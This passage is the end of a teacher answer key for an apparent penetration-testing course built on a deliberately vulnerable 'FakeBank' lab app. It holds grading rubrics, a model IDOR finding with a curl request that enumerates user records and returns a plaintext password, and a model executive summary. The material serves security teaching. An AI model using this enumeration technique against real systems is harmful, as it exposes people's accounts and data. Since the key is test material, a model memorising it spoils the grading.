| Description | 3 | Clear, accurate, non-technical language |
| Impact | 3 | Business impact explained, data at risk identified |
| Steps to Reproduce | 4 | Complete, reproducible, numbered steps |
| Evidence | 2 | Actual curl commands and responses included |
| Remediation | 2 | Specific, actionable, code-level fixes |

**Example of an A+ answer:**

```
FINDING TITLE: Insecure Direct Object Reference (IDOR) in User Profile API Exposes All Customer Data

SEVERITY: Critical

OWASP CATEGORY: A01:2021 — Broken Access Control

DESCRIPTION:
The /api/v1/users/:id endpoint returns complete user profiles including 
passwords, email addresses, and account balances for ANY user when accessed 
with ANY user ID. No authentication or authorization checks are performed.

IMPACT:
An attacker can enumerate all user accounts by incrementing the ID parameter,
gaining access to plain-text passwords, personal email addresses, and financial
data. This could lead to complete account takeover for all 1M+ customers,
identity theft, and financial fraud.

STEPS TO REPRODUCE:
1. Open a terminal or Burp Suite
2. Send: GET http://localhost:3000/api/v1/users/1
3. Observe that admin credentials are returned including password "admin123"
4. Increment ID to 2, 3, 4... to enumerate all accounts
5. No authentication token is required for any request

EVIDENCE:
$ curl http://localhost:3000/api/v1/users/1
{"success":true,"user":{"id":1,"username":"admin","password":"admin123",
"email":"admin@fakebank.com","balance":1000000,"role":"admin"...}}

REMEDIATION:
1. Require authentication (JWT/session) on all /api/v1/users endpoints
2. Add authorization check: users can only access their own profile (req.user.id === req.params.id)
3. Admins can access all profiles with role check
4. NEVER return password fields in API responses
5. Implement rate limiting to prevent enumeration
```

---

## Exercise 11.2 — Executive Summary (20 pts)

**Grading rubric:**

| Component | Max Points | Criteria |
|-----------|-----------|----------|
| Security posture | 4 | Accurate assessment, professional tone |
| Vulnerability counts | 4 | Reasonably accurate numbers by severity |
| Top 3 risks | 6 | Business-focused, non-technical language |
| Prioritized fixes | 4 | Logical order, most critical first |
| Language | 2 | No jargon, executive-appropriate |

**Example Executive Summary (A+ answer):**

> **FakeBank Security Assessment — Executive Summary**
>
> **Overall Assessment:** FakeBank's web application has **critical security deficiencies** that, if exploited, would result in complete compromise of all customer data, financial loss, and severe regulatory penalties. Immediate remediation is required before this application can be considered production-ready.
>
> **Findings Summary:**
> - **Critical:** 8 vulnerabilities
> - **High:** 6 vulnerabilities  
> - **Medium:** 5 vulnerabilities
> - **Low/Informational:** 4 vulnerabilities
>
> **Top 3 Business Risks:**
> 1. **Complete Customer Data Breach:** Any person on the internet can access ALL customer accounts, passwords, and financial balances without logging in. This would violate data protection regulations and could result in lawsuits and fines exceeding $10M.
> 2. **Financial Fraud:** The money transfer system can be manipulated to steal funds from any customer account without their knowledge or consent. There are no transaction controls or fraud detection.
> 3. **Administrative Takeover:** An attacker can promote themselves to administrator and gain full control of the banking platform, including the ability to delete accounts and access confidential business reports.
>
> **Recommended Priority:**
> 1. **Immediately:** Add authentication to ALL API endpoints and fix access controls
> 2. **Within 1 week:** Remove debug endpoints, encrypt passwords, fix token management
> 3. **Within 1 month:** Implement security headers, input validation, rate limiting
> 4. **Ongoing:** Security training for developers, regular penetration testing

---

# FINAL GRADE CALCULATION

Add up points from all modules. Total possible: **450 points**.

| Score | Grade | Title |
|-------|-------|-------|
| 400-450 | A+ | 🏆 Elite Pentester |
| 350-399 | A | 🔴 Red Team Operator |
| 300-349 | B | 🟠 Security Analyst |
| 250-299 | C | 🟡 Junior Tester |
| 200-249 | D | 🟢 Apprentice |
| Below 200 | F | 📚 Keep Studying |

---
*CONFIDENTIAL — TEACHER ANSWER KEY — Do Not Distribute to Students*
